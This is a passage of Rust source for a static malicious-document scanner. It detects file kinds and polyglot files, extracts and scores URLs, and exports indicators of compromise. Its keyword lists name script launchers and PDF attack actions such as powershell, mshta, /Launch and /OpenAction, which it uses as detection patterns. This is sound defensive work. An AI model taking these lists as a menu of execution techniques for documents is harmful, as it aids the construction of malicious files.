//! Static triage tool for malicious documents. It reads the files itself and runs no other
//! program.

use chrono::Utc;
use clap::Parser;
use rayon::prelude::*;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

mod archive;
mod attack;
mod cells;
mod cfb;
mod conceal;
mod crypt;
mod decode;
mod document;
mod emulate;
mod filters;
mod fold;
mod html;
mod interp;
mod keywords;
mod links;
mod lnk;
mod lure;
mod mime;
mod obfuscation;
mod objects;
mod ole;
mod onenote;
mod ooxml;
mod pcode;
mod pdfcrypt;
mod qr;
mod rtf;
mod rules;
mod script;
mod shellcode;
mod similar;
mod vba;
mod xlm;
mod xlsb;
mod zip;

// ---- Constants ----

const SUSPICIOUS_KEYWORDS: &[&str] = &[
    "/JS",
    "/JavaScript",
    "/AA",
    "/OpenAction",
    "/Launch",
    "/EmbeddedFile",
    "/JBIG2Decode",
    "/RichMedia",
    "/XFA",
    "/URI",
    "/ObjStm",
];

const KNOWN_ACTION_TYPES: &[&str] = &[
    "URI",
    "JavaScript",
    "Launch",
    "GoToR",
    "GoToE",
    "SubmitForm",
    "ImportData",
    "Named",
    "Rendition",
    "ResetForm",
    "Hide",
];

const STREAM_SUSPICIOUS_PATTERNS: &[(&str, &str)] = &[
    ("app.launchurl", r"app\.launchurl"),
    ("this.submitform", r"this\.submitform"),
    ("util.printf", r"util\.printf"),
    ("exportdataobject", "exportdataobject"),
    ("importdataobject", "importdataobject"),
    ("powershell", "powershell"),
    ("cmd.exe", r"cmd\.exe"),
    ("wscript", "wscript"),
    ("mshta", "mshta"),
    ("javascript", "javascript"),
    ("openaction", "/openaction"),
    ("launch", "/launch"),
    ("embeddedfile", "/embeddedfile"),
];

const SUSPICIOUS_FILTER_NAMES: &[&str] = &[
    "/FlateDecode",
    "/ASCIIHexDecode",
    "/ASCII85Decode",
    "/LZWDecode",
    "/RunLengthDecode",
    "/CCITTFaxDecode",
    "/JBIG2Decode",
    "/DCTDecode",
    "/JPXDecode",
    "/Crypt",
];

const SUSPICIOUS_TLDS: &[&str] = &[".zip", ".top", ".xyz", ".click", ".work", ".rest", ".cfd"];

// ---- Types ----

#[derive(Debug, Clone, Serialize, Deserialize)]
struct FileMetadata {
    path: String,
    size_bytes: u64,
    hashes: BTreeMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct RawStructure {
    xref_count: usize,
    trailer_count: usize,
    startxref_count: usize,
    startxref_values: Vec<i64>,
    eof_count: usize,
    trailing_bytes_after_last_eof: usize,
    anomalies: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct ExploitSignals {
    objstm_density: f64,
    stream_count: i64,
    findings: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct FilterChainEntry {
    filters: Vec<String>,
    count: usize,
    reason: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Features {
    pdfid_counts: BTreeMap<String, i64>,
    /// How many of the counted names were written with #xx codes to hide them.
    #[serde(default)]
    pdfid_hidden_counts: BTreeMap<String, i64>,
    pdfid_meta_counts: BTreeMap<String, i64>,
    entropy: BTreeMap<String, f64>,
    urls: Vec<String>,
    domains: Vec<String>,
    action_types: BTreeMap<String, i64>,
    decoded_stream_keyword_hits: BTreeMap<String, i64>,
    url_risks: BTreeMap<String, Vec<String>>,
    suspicious_filter_chains: Vec<FilterChainEntry>,
    action_dictionary_anomalies: Vec<String>,
    raw_structure: RawStructure,
    exploit_signals: ExploitSignals,
    uri_count: i64,
    unreferenced_object_count: i64,
    objstm_ids: Vec<i64>,
    uri_object_ids: Vec<i64>,
    uri_objects_dump: BTreeMap<String, String>,
    /// What the file says about its encryption, if it is encrypted.
    #[serde(default)]
    encryption: Option<objects::Encryption>,
    /// What of the file could not be read, and why.
    #[serde(default)]
    analysis_notes: Vec<String>,
    /// The links that lie over a picture or over much of their page: where the reader is
    /// meant to click.
    #[serde(default)]
    click_targets: Vec<links::ClickTarget>,
    /// What the pages show and where the links go: what tells a lure from a document.
    #[serde(default)]
    layout: lure::Layout,
    /// The files that are embedded in the file. They are reported under `document`.
    #[serde(skip)]
    attachments: Vec<objects::Attachment>,
    /// The JavaScript of the file. It is reported under `document`.
    #[serde(skip)]
    scripts: Vec<(i64, String)>,
    /// What the file says about itself: its author, the program that wrote it and the like.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    properties: BTreeMap<String, String>,
    /// Text that a script takes from elsewhere in the file. It is reported under `document`.
    #[serde(skip)]
    script_texts: Vec<(String, String)>,
    /// What the QR codes in the pictures of the file say. It is reported under `document`.
    #[serde(skip)]
    qr_codes: Vec<(i64, String)>,
    /// What the QR codes say that pages draw with boxes. It is reported under `document`.
    #[serde(skip)]
    qr_drawn: Vec<(i64, String)>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Triage {
    score: i64,
    severity: String,
    reasons: Vec<String>,
    /// The techniques of MITRE ATT&CK that the indicators of the file stand for.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    attack: Vec<attack::Technique>,
}

/// Whether what is taken out of a file is saved next to the reports.
static EXTRACT: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Report {
    generated_utc: String,
    metadata: FileMetadata,
    /// What kind of file it is: `pdf`, `rtf`, `ooxml`, `ole`, `onenote`, `mime`, `lnk`, `html`,
    /// `archive` or `script`.
    #[serde(default = "pdf")]
    file_type: String,
    /// What was found in a PDF.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    features: Option<Features>,
    /// What was found in a document that is not a PDF, or in the files that are embedded in
    /// a PDF.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    document: Option<document::DocumentFeatures>,
    triage: Triage,
    /// The folder the macros and embedded files were saved to.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    extracted_to: Option<String>,
    /// What the file can have in common with other files: see `similar.rs`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    fingerprints: Vec<similar::Fingerprint>,
}

fn pdf() -> String {
    "pdf".to_string()
}

/// How severe a severity is, as a number.
fn severity_rank(severity: &str) -> u8 {
    match severity {
        "high" => 3,
        "medium" => 2,
        "low" => 1,
        _ => 0,
    }
}

/// One field of a CSV line. Text that could be read as a formula by a spreadsheet gets a
/// quote mark in front, so that opening the file runs nothing.
fn csv_field(text: &str) -> String {
    let text: String = text
        .chars()
        .map(|character| match character {
            '\r' | '\n' => ' ',
            character => character,
        })
        .collect();
    let text = match text.starts_with(['=', '+', '-', '@']) {
        true => format!("'{text}"),
        false => text,
    };
    match text.contains([',', '"']) {
        true => format!("\"{}\"", text.replace('"', "\"\"")),
        false => text,
    }
}

/// The first line of the CSV file of indicators of compromise.
const IOC_HEADER: &str = "file,file_sha256,severity,score,kind,value,detail";

impl Report {
    /// The lines of the CSV file of indicators of compromise for this file.
    fn ioc_lines(&self) -> Vec<String> {
        let mut rows: Vec<(&str, String, String)> = Vec::new();
        for (name, hash) in &self.metadata.hashes {
            rows.push(("file_hash", hash.clone(), name.clone()));
        }
        // A PDF with embedded files has URLs of its own and those of the files
        let mut places = Vec::new();
        if let Some(features) = &self.features {
            places.push((&features.urls, &features.domains, &features.url_risks));
        }
        if let Some(document) = &self.document {
            places.push((&document.urls, &document.domains, &document.url_risks));
        }
        if places.is_empty() {
            return Vec::new();
        }
        let mut seen = BTreeSet::new();
        for (urls, _, risks) in &places {
            for url in urls.iter().filter(|url| seen.insert(("url", url.as_str()))) {
                let risk = risks
                    .get(url)
                    .map(|risks| risks.join(" "))
                    .unwrap_or_default();
                rows.push(("url", url.clone(), risk));
            }
        }
        for (_, domains, _) in &places {
            for domain in domains
                .iter()
                .filter(|domain| seen.insert(("domain", domain.as_str())))
            {
                rows.push(("domain", domain.clone(), String::new()));
            }
        }
        if let Some(document) = &self.document {
            for embedded in &document.embedded {
                rows.push((
                    "embedded_sha256",
                    embedded.sha256.clone(),
                    format!(
                        "{} ({}, {} bytes)",
                        embedded.name, embedded.kind, embedded.size
                    ),
                ));
            }
            for module in &document.macros {
                rows.push(("macro_sha256", module.sha256.clone(), module.name.clone()));
            }
            for (name, value) in &document.properties {
                rows.push(("property", value.clone(), name.clone()));
            }
            for indicator in &document.indicators {
                rows.push((
                    "indicator",
                    indicator.id.clone(),
                    indicator.evidence.join(" | "),
                ));
            }
        }
        if let Some(features) = &self.features {
            for (name, value) in &features.properties {
                rows.push(("property", value.clone(), name.clone()));
            }
        }
        for fingerprint in &self.fingerprints {
            rows.push((
                "fingerprint",
                fingerprint.value.clone(),
                fingerprint.kind.clone(),
            ));
        }
        for technique in &self.triage.attack {
            rows.push(("attack", technique.id.clone(), technique.name.clone()));
        }
        for reason in &self.triage.reasons {
            rows.push(("reason", reason.clone(), String::new()));
        }
        let sha256 = self
            .metadata
            .hashes
            .get("sha256")
            .cloned()
            .unwrap_or_default();
        rows.into_iter()
            .map(|(kind, value, detail)| {
                [
                    self.metadata.path.as_str(),
                    sha256.as_str(),
                    self.triage.severity.as_str(),
                    &self.triage.score.to_string(),
                    kind,
                    &value,
                    &detail,
                ]
                .map(csv_field)
                .join(",")
            })
            .collect()
    }

    fn url_count(&self) -> usize {
        let mut urls: BTreeSet<&str> = BTreeSet::new();
        if let Some(features) = &self.features {
            urls.extend(features.urls.iter().map(String::as_str));
        }
        if let Some(document) = &self.document {
            urls.extend(document.urls.iter().map(String::as_str));
        }
        urls.len()
    }
}

/// The endings of the file names that are analyzed in a folder.
const DOCUMENT_ENDINGS: &[&str] = &[
    "pdf",
    "rtf",
    "docx",
    "docm",
    "dotx",
    "dotm",
    "xlsx",
    "xlsm",
    "xltx",
    "xltm",
    "xlam",
    "xlsb",
    "pptx",
    "pptm",
    "potx",
    "potm",
    "ppsx",
    "ppsm",
    "ppam",
    "sldx",
    "sldm",
    "doc",
    "dot",
    "xls",
    "xlt",
    "xla",
    "xlm",
    "ppt",
    "pot",
    "pps",
    "ppa",
    "msg",
    "one",
    "eml",
    "mht",
    "mhtml",
    "lnk",
    "htm",
    "html",
    "hta",
    "svg",
    "zip",
    "iso",
    "img",
    "gz",
    "rar",
    "7z",
    "cab",
    "vhd",
    "vhdx",
    "js",
    "jse",
    "vbs",
    "vbe",
    "wsf",
    "wsh",
    "ps1",
    "psm1",
    "bat",
    "cmd",
    "sct",
    "settingcontent-ms",
];

/// The kinds of files that are read.
#[derive(Debug, Clone, Copy, PartialEq)]
enum FileKind {
    Pdf,
    Rtf,
    /// Office Open XML: docx, xlsx, pptx and their kin.
    Ooxml,
    /// An OLE file: doc, xls, ppt, msg and their kin.
    Ole,
    /// A OneNote section.
    OneNote,
    /// An email message or MHTML document.
    Mime,
    /// A Windows shortcut.
    Lnk,
    /// An HTML page, HTML application or SVG picture.
    Html,
    /// An archive or disk image.
    Archive,
    /// A script: JScript, VBScript, PowerShell or batch commands.
    Script,
    /// A kind of file that is known but not read.
    Other(&'static str),
}

/// Tells the kind of a file from its content, whatever its name says. A file that is none of
/// the other kinds is read as a PDF if it is named as one or has a mark of one, since a PDF
/// may be damaged or start with other bytes.
/// The bytes of a text in UTF-16, which starts with a byte order mark, as UTF-8. `None` for
/// other bytes, and for bytes that are no text after all.
fn from_utf16(data: &[u8]) -> Option<Vec<u8>> {
    let low_first = match data.get(..2)? {
        [0xff, 0xfe] => true,
        [0xfe, 0xff] => false,
        _ => return None,
    };
    let units: Vec<u16> = data[2..]
        .chunks_exact(2)
        .map(|pair| match low_first {
            true => u16::from_le_bytes([pair[0], pair[1]]),
            false => u16::from_be_bytes([pair[0], pair[1]]),
        })
        .collect();
    let text = String::from_utf16_lossy(&units);
    let plain = text
        .chars()
        .take(4096)
        .filter(|character| character.is_ascii_graphic() || character.is_ascii_whitespace())
        .count();
    (plain * 10 >= text.chars().take(4096).count() * 7).then(|| text.into_bytes())
}

/// What is said of a file that can be read as two kinds of file.
const TWO_KINDS: &str = "The file can be read as two kinds of file. The program that opens it as the one kind finds something else in it than a scanner that reads it as the other";

/// Reads the file as the other kinds of file that it also is. A PDF is known to its reader
/// by a mark in its first 1,024 bytes, a ZIP file by the directory at its end, and script by
/// its tags wherever they stand, so one file can be two of them, or one of them after the
/// start of yet another kind. Each reading is given with what it is.
fn other_readings(
    kind: &FileKind,
    path: &Path,
    data: &[u8],
) -> Vec<(String, document::DocumentFeatures)> {
    let mut found = Vec::new();
    let ending = path
        .extension()
        .map(|ending| ending.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    let is_zip = matches!(kind, FileKind::Ooxml | FileKind::Archive);

    // A PDF, by the mark in the first bytes
    let mark = data[..data.len().min(1024)]
        .windows(4)
        .position(|mark| mark == b"%PDF");
    // A PDF that is stored as the first file of an archive is read as a file of the archive
    let is_stored_file = |at: usize| {
        zip::entries(data)
            .iter()
            .any(|entry| zip::data_start(data, entry) == Some(at))
    };
    let reads_pdf = match kind {
        FileKind::Rtf | FileKind::Mime | FileKind::Html | FileKind::Script | FileKind::Lnk => {
            mark.is_some()
        }
        FileKind::Ooxml | FileKind::Archive => mark.is_some_and(|at| !is_stored_file(at)),
        _ => false,
    };
    if reads_pdf {
        found.push((
            "a PDF, by the mark in its first bytes".to_string(),
            ole::pdf(data, 0),
        ));
    }

    // A ZIP file, by the directory at its end. An OLE file and a PDF can hold a ZIP file
    // as one of their own parts, which is read as that: only one that ends where the file
    // ends is a second kind
    let at_end = || {
        zip::end(data).is_some_and(|end| {
            data.len() - end <= 16 && data[end..].iter().all(u8::is_ascii_whitespace)
        })
    };
    let reads_zip = match kind {
        FileKind::Ooxml | FileKind::Archive | FileKind::OneNote | FileKind::Other(_) => false,
        FileKind::Ole | FileKind::Pdf => at_end(),
        _ => zip::has_directory(data),
    };
    if reads_zip {
        let entries = zip::entries(data);
        let reading = match ooxml::is_document(&entries) {
            true => ooxml::examine_inside(data, 0),
            false => archive::examine_inside(data, 0),
        };
        found.push((
            "a ZIP file, by the directory at its end".to_string(),
            reading,
        ));
    }

    // Script after other bytes, which the program for HTML applications runs from a
    // shortcut or from any file that is named as an HTML application
    let reads_page = !is_zip && matches!(kind, FileKind::Lnk)
        || ending == "hta" && !matches!(kind, FileKind::Html | FileKind::Script);
    if let Some(at) = html::page_start(data).filter(|_| reads_page) {
        found.push((
            format!("an HTML application, after {at} other bytes"),
            html::examine_inside(&data[at..], 0),
        ));
    }
    // A page that was read as one, and stands after bytes that are no text
    let after_bytes = match kind {
        FileKind::Html if !html::is_page(data) => html::page_start(data).filter(|&at| {
            data[..at]
                .iter()
                .any(|byte| *byte < 9 || (14..32).contains(byte))
        }),
        _ => None,
    };
    if let Some(at) = after_bytes {
        found.push((
            format!("an HTML application, after {at} other bytes"),
            document::DocumentFeatures::default(),
        ));
    }
    found
}

/// Takes what the other readings of the file found into what was found in the file.
fn with_other_readings(
    mut document: document::DocumentFeatures,
    others: Vec<(String, document::DocumentFeatures)>,
) -> document::DocumentFeatures {
    for (what, reading) in others {
        document.found("file_of_two_kinds", TWO_KINDS, 4, &what);
        let within = format!("read as {}", what.split(',').next().unwrap_or(&what));
        document.absorb(reading, &within);
    }
    find_urls(&mut document);
    document
}

fn file_kind(path: &Path, data: &[u8]) -> FileKind {
    let start = data.strip_prefix(&[0xef, 0xbb, 0xbf]).unwrap_or(data);
    let start = &start[start
        .iter()
        .take(64)
        .position(|byte| !byte.is_ascii_whitespace())
        .unwrap_or(0)..];
    if start.starts_with(b"{\\rt") {
        FileKind::Rtf
    } else if data.starts_with(b"PK\x03\x04") && !zip::entries(data).is_empty() {
        match ooxml::is_document(&zip::entries(data)) {
            true => FileKind::Ooxml,
            false => FileKind::Archive,
        }
    } else if data.starts_with(&cfb::MAGIC) {
        FileKind::Ole
    } else if data.starts_with(&onenote::MAGIC) {
        FileKind::OneNote
    } else if archive::kind(data).is_some_and(|kind| kind != "ZIP archive") {
        FileKind::Archive
    } else if data.starts_with(&lnk::MAGIC) {
        FileKind::Lnk
    } else if ooxml::is_flat(data) {
        FileKind::Ooxml
    } else if !data[..data.len().min(1024)]
        .windows(4)
        .any(|mark| mark == b"%PDF")
        && zip::has_directory(data)
    {
        // A ZIP file is read from its end. It stays one with other bytes before it, or with
        // a first entry that is damaged, which Office offers to recover
        match ooxml::is_document(&zip::entries(data)) {
            true => FileKind::Ooxml,
            false => FileKind::Archive,
        }
    } else if mime::is_message(data) {
        FileKind::Mime
    } else if html::is_page(data) {
        FileKind::Html
    } else {
        // A script is told by its name, and a PDF by its name or its marks
        let ending = path
            .extension()
            .map(|ending| ending.to_string_lossy().to_ascii_lowercase())
            .unwrap_or_default();
        if script::is_script(&ending, data) {
            return FileKind::Script;
        }
        // A file that is named as a page is shown as one by a browser, with or without the
        // tags a page starts with, and one that is named as an HTML application is searched
        // for its script by the program that runs it, whatever its first bytes are
        let named_page = matches!(ending.as_str(), "htm" | "html" | "xhtml" | "shtml" | "hta");
        if named_page && (html::has_tags(data) || html::page_start(data).is_some()) {
            return FileKind::Html;
        }
        let has = |place: &[u8], mark: &[u8]| place.windows(mark.len()).any(|found| found == mark);
        let start = &data[..data.len().min(1024)];
        // A PDF whose header is missing still has the marks of its objects
        let is_pdf = ending == "pdf"
            || has(start, b"%PDF")
            || has(data, b"endobj")
            || has(data, b"startxref");
        // What starts as a ZIP file and has no entries is an archive that cannot be read,
        // unless it has the mark of a PDF, which a reader takes anywhere in the first bytes
        let is_zip = data.starts_with(b"PK\x03\x04") || data.starts_with(b"PK\x05\x06");
        match is_pdf {
            false if is_zip => FileKind::Archive,
            false => FileKind::Other("the file is none of the kinds of documents that are read"),
            true => FileKind::Pdf,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct BatchEntry {
    path: String,
    relative_path: String,
    status: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    triage: Option<Triage>,
    #[serde(skip_serializing_if = "Option::is_none")]
    url_count: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    json_report: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    text_report: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct BatchSummary {
    total_files: usize,
    errors: usize,
    severity_counts: BTreeMap<String, usize>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct BatchReport {
    generated_utc: String,
    target_directory: String,
    summary: BatchSummary,
    /// The files that have something in common, in groups: see `similar.rs`.
    #[serde(default)]
    similar_files: Vec<similar::Group>,
    files: Vec<BatchEntry>,
}

// ---- CLI ----

#[derive(Parser, Debug)]
#[command(
    name = "maldocscan",
    version,
    about = "Static triage tool for malicious documents: PDF, RTF, Office, email, OneNote, shortcut and HTML files"
)]
struct Cli {
    /// Path to the suspect file
    #[arg(value_name = "FILE")]
    pdf: Option<String>,

    /// Directory containing files to analyze in batch mode (documents of every kind that is read, by the ending of their names)
    #[arg(long)]
    batch_dir: Option<String>,

    /// Recursively scan subdirectories in batch mode
    #[arg(long, default_value_t = false)]
    recursive: bool,

    /// Number of parallel workers for batch mode
    #[arg(long, default_value_t = default_worker_count())]
    workers: usize,

    /// Directory for JSON/TXT output
    #[arg(short, long, default_value = "pdf_analysis_reports")]
    output_dir: String,

    /// Save the source of macros and the embedded files next to the reports. The files are
    /// named so that they cannot be started by mistake
    #[arg(long, default_value_t = false)]
    extract: bool,

    /// Save a CSV file of what can be searched for elsewhere: hashes, URLs, domains, embedded
    /// files, macros and indicators, one on each line
    #[arg(long, default_value_t = false)]
    iocs: bool,

    /// Print the JSON report of a single file instead of the summary
    #[arg(long, default_value_t = false)]
    json: bool,

    /// A password to try on encrypted Office files, PDFs and ZIP archives, next to the one that
    /// Excel tries by itself. Can be given more than once
    #[arg(long, value_name = "TEXT")]
    password: Vec<String>,

    /// Put the compiled form (p-code) of every VBA module into the report, taken apart into
    /// its instructions. Without this it is there only where it differs from the source
    #[arg(long, default_value_t = false)]
    pcode: bool,

    /// Rules in a part of the YARA language, to match against the file and what is taken out
    /// of it: a file, or a folder of .yar and .yara files
    #[arg(long, value_name = "PATH")]
    rules: Option<String>,

    /// End with exit code 3 if a file is of this severity or above: low, medium or high
    #[arg(long, value_name = "SEVERITY", value_parser = ["low", "medium", "high"])]
    fail_on: Option<String>,

    /// No longer used: the program runs no other programs that could hang
    #[arg(long, hide = true)]
    timeout: Option<u64>,
}

fn default_worker_count() -> usize {
    let cpus = std::thread::available_parallelism()
        .map(|n| n.get())
        .unwrap_or(2);
    cpus.clamp(1, 8)
}

// ---- Helpers ----

fn hex_digest(bytes: impl AsRef<[u8]>) -> String {
    bytes
        .as_ref()
        .iter()
        .map(|b| format!("{:02x}", b))
        .collect::<String>()
}

fn md5_digest(data: &[u8]) -> String {
    use md5::Digest as _;

    hex_digest(md5::Md5::digest(data))
}

fn sha1_digest(data: &[u8]) -> String {
    use sha1::Digest as _;

    hex_digest(sha1::Sha1::digest(data))
}

fn sha256_digest(data: &[u8]) -> String {
    use sha2::Digest as _;

    hex_digest(sha2::Sha256::digest(data))
}

fn file_metadata(path: &Path, data: &[u8]) -> FileMetadata {
    let mut hashes = BTreeMap::new();
    hashes.insert("md5".into(), md5_digest(data));
    hashes.insert("sha1".into(), sha1_digest(data));
    hashes.insert("sha256".into(), sha256_digest(data));

    FileMetadata {
        path: path.to_string_lossy().to_string(),
        size_bytes: data.len() as u64,
        hashes,
    }
}

// ---- Parsing Functions ----

fn extract_urls(text: &str) -> Vec<String> {
    let re = Regex::new(r#"(?i)https?://[^\s\)\]>"']+"#).unwrap();
    let mut seen = BTreeSet::new();
    let mut urls = Vec::new();
    for m in re.find_iter(text) {
        let u = m.as_str().to_string();
        if seen.insert(u.clone()) {
            urls.push(u);
        }
    }
    urls.sort();
    urls
}

fn domain_from_url(u: &str) -> Option<String> {
    url::Url::parse(u).ok().and_then(|parsed| {
        let host = parsed.host_str().unwrap_or("");
        if host.is_empty() {
            None
        } else {
            Some(host.to_lowercase())
        }
    })
}

fn looks_suspicious_domain(domain: &str) -> bool {
    if domain.is_empty() {
        return false;
    }
    let lower = domain.to_lowercase();
    for tld in SUSPICIOUS_TLDS {
        if lower.ends_with(tld) {
            return true;
        }
    }
    if Regex::new(r"[a-f0-9]{20,}").unwrap().is_match(&lower) {
        return true;
    }
    false
}

fn parse_action_types(combined_text: &str) -> BTreeMap<String, i64> {
    let mut counts = BTreeMap::new();
    for action in KNOWN_ACTION_TYPES {
        let pattern = format!(r"/S\s*/{}\b", regex::escape(action));
        let re = Regex::new(&pattern).unwrap();
        let count = re.find_iter(combined_text).count() as i64;
        if count > 0 {
            counts.insert(action.to_string(), count);
        }
    }
    counts
}

fn scan_decoded_stream_keywords(combined_text: &str) -> BTreeMap<String, i64> {
    let lower = combined_text.to_lowercase();
    let mut hits = BTreeMap::new();
    for (label, pattern) in STREAM_SUSPICIOUS_PATTERNS {
        let re = Regex::new(pattern).unwrap();
        let count = re.find_iter(&lower).count() as i64;
        if count > 0 {
            hits.insert(label.to_string(), count);
        }
    }
    hits
}

fn assess_url_risks(u: &str) -> Vec<String> {
    let mut risks = BTreeSet::new();

    let parsed = match url::Url::parse(u) {
        Ok(p) => p,
        Err(_) => return vec![],
    };

    let host = parsed.host_str().unwrap_or("").to_lowercase();
    if host.is_empty() {
        return vec!["missing_host".into()];
    }

    // User details that look like a host, as in https://bank.example@other.example, or a
    // password. A key alone, as error reporting services have it in their addresses, is not
    // counted
    if parsed.username().contains('.') || parsed.password().is_some() {
        risks.insert("userinfo_in_url".to_string());
    }

    // Punycode
    let labels: Vec<&str> = host.split('.').filter(|l| !l.is_empty()).collect();
    if labels.iter().any(|l| l.starts_with("xn--")) {
        risks.insert("punycode_domain".to_string());
    }

    // IP literal
    if host.parse::<std::net::Ipv4Addr>().is_ok() || host.parse::<std::net::Ipv6Addr>().is_ok() {
        risks.insert("ip_literal_host".to_string());
    }

    // Many subdomains: three or more names before the name that was registered, `www` not
    // counted. `www.ars.usda.gov` has one, `login.bank.example.account.other.example` four
    let registered = match labels.as_slice() {
        [.., second, top]
            if top.len() == 2
                && matches!(
                    *second,
                    "co" | "com" | "org" | "net" | "gov" | "ac" | "edu" | "or" | "ne" | "go"
                ) =>
        {
            3
        }
        _ => 2,
    };
    let before = labels
        .iter()
        .take(labels.len().saturating_sub(registered))
        .filter(|label| **label != "www")
        .count();
    let is_number = host.parse::<std::net::Ipv4Addr>().is_ok();
    if before >= 3 && !is_number {
        risks.insert("many_subdomains".to_string());
    }

    // Very long host
    if host.len() > 60 {
        risks.insert("very_long_host".to_string());
    }

    // Suspicious TLD
    let sus_tld_re = Regex::new(r"\.(zip|top|xyz|click|work|rest|cfd)$").unwrap();
    if sus_tld_re.is_match(&host) {
        risks.insert("suspicious_tld".to_string());
    }

    // Long token in path or query
    let path_and_query =
        format!("{}?{}", parsed.path(), parsed.query().unwrap_or("")).to_lowercase();
    let long_token_re = Regex::new(r"[a-z0-9_-]{24,}").unwrap();
    if long_token_re.is_match(&path_and_query) {
        risks.insert("long_token_in_path_or_query".to_string());
    }

    // Credential or token lure terms
    let lure_re = Regex::new(
        r"(?:^|[^a-z])(log-?in|verify|verification|sign-?in|auth|token|session)(?:[^a-z]|$)",
    )
    .unwrap();
    if lure_re.is_match(&path_and_query) {
        risks.insert("credential_or_token_lure_terms".to_string());
    }

    let mut result: Vec<String> = risks.into_iter().collect();
    result.sort();
    result
}

/// The kinds of URL risk that say much: an ordinary page or document seldom has them.
const TELLING_URL_RISKS: &[&str] = &[
    "ip_literal_host",
    "punycode_domain",
    "suspicious_tld",
    "userinfo_in_url",
];

/// The most addresses of a file in which every address with a risk is counted.
const MOST_URLS_COUNTED_ONE_BY_ONE: usize = 20;

/// What the URL checks add to the score, and the reason that says so. A telling kind of risk
/// adds 2, once, however many addresses have it. The other kinds (many subdomains, a very
/// long host, a long token, a lure word) add 1 for every address that has one, as long as the
/// file has few addresses: in a short message every address was put there on purpose. A page
/// with dozens of addresses has long tokens and words like `login` among them by chance, so
/// there the other kinds add 1 together. The most that is added is 6.
fn url_risk_score(
    url_risks: &BTreeMap<String, Vec<String>>,
    addresses: usize,
) -> Option<(i64, String)> {
    let kinds: BTreeSet<&str> = url_risks
        .values()
        .flat_map(|risks| risks.iter().map(String::as_str))
        .collect();
    if kinds.is_empty() {
        return None;
    }
    let telling = kinds
        .iter()
        .filter(|kind| TELLING_URL_RISKS.contains(kind))
        .count() as i64;
    let others = url_risks
        .values()
        .flatten()
        .filter(|kind| !TELLING_URL_RISKS.contains(&kind.as_str()))
        .count() as i64;
    let others = match addresses > MOST_URLS_COUNTED_ONE_BY_ONE {
        true => others.min(1),
        false => others,
    };
    let listed: Vec<&str> = kinds.into_iter().collect();
    Some((
        (telling * 2 + others).min(6),
        format!("URL risk indicators found: {}", listed.join(", ")),
    ))
}

fn parse_suspicious_filter_chains(combined_text: &str) -> Vec<FilterChainEntry> {
    let re = Regex::new(r"/Filter\s*\[([^\]]+)\]").unwrap();
    let filter_name_re = Regex::new(r"/[A-Za-z0-9]+").unwrap();
    let filter_set: BTreeSet<&str> = SUSPICIOUS_FILTER_NAMES.iter().copied().collect();
    let mut results = Vec::new();

    for cap in re.captures_iter(combined_text) {
        let inner = &cap[1];
        let filters: Vec<String> = filter_name_re
            .find_iter(inner)
            .map(|m| m.as_str().to_string())
            .collect();
        if filters.len() < 2 {
            continue;
        }
        let mut unique: Vec<String> = filters
            .iter()
            .cloned()
            .collect::<BTreeSet<_>>()
            .into_iter()
            .collect();
        unique.sort();
        let suspicious = unique.iter().any(|f| filter_set.contains(f.as_str()));
        if suspicious {
            results.push(FilterChainEntry {
                filters: unique,
                count: filters.len(),
                reason: "multiple_filters_in_chain".to_string(),
            });
        }
    }
    results
}

fn parse_action_dictionary_anomalies(combined_text: &str) -> Vec<String> {
    let mut anomalies = BTreeSet::new();

    // /Type /Action without /S /SomeAction
    if Regex::new(r"/Type\s*/Action")
        .unwrap()
        .is_match(combined_text)
        && !Regex::new(r"/S\s*/[A-Za-z]+")
            .unwrap()
            .is_match(combined_text)
    {
        anomalies.insert("action_dictionary_without_S_key".to_string());
    }

    // /Launch with /Win payload
    if Regex::new(r"/S\s*/Launch").unwrap().is_match(combined_text)
        && Regex::new(r"/Win\s*<<").unwrap().is_match(combined_text)
    {
        anomalies.insert("launch_action_with_windows_payload".to_string());
    }

    // /SubmitForm to remote URL
    if Regex::new(r"/S\s*/SubmitForm")
        .unwrap()
        .is_match(combined_text)
        && Regex::new(r"(?i)/F\s*\(https?://")
            .unwrap()
            .is_match(combined_text)
    {
        anomalies.insert("submitform_to_remote_url".to_string());
    }

    // /GoToR to remote URL
    if Regex::new(r"/S\s*/GoToR").unwrap().is_match(combined_text)
        && Regex::new(r"(?i)/F\s*\(https?://")
            .unwrap()
            .is_match(combined_text)
    {
        anomalies.insert("gotor_action_to_remote_url".to_string());
    }

    anomalies.into_iter().collect()
}

fn analyze_raw_pdf_structure(data: &[u8]) -> RawStructure {
    // Use lossy conversion to preserve byte positions while enabling regex scans
    let text = data.iter().map(|&b| b as char).collect::<String>();

    let eof_count = Regex::new(r"%%EOF").unwrap().find_iter(&text).count();
    let xref_count = Regex::new(r"\bxref\b").unwrap().find_iter(&text).count();
    let trailer_count = Regex::new(r"\btrailer\b").unwrap().find_iter(&text).count();

    let startxref_re = Regex::new(r"startxref\s*(\d+)").unwrap();
    let startxref_values: Vec<i64> = startxref_re
        .captures_iter(&text)
        .filter_map(|cap| cap[1].parse::<i64>().ok())
        .collect();

    let trailing_bytes_after_last_eof = if let Some(pos) = text.rfind("%%EOF") {
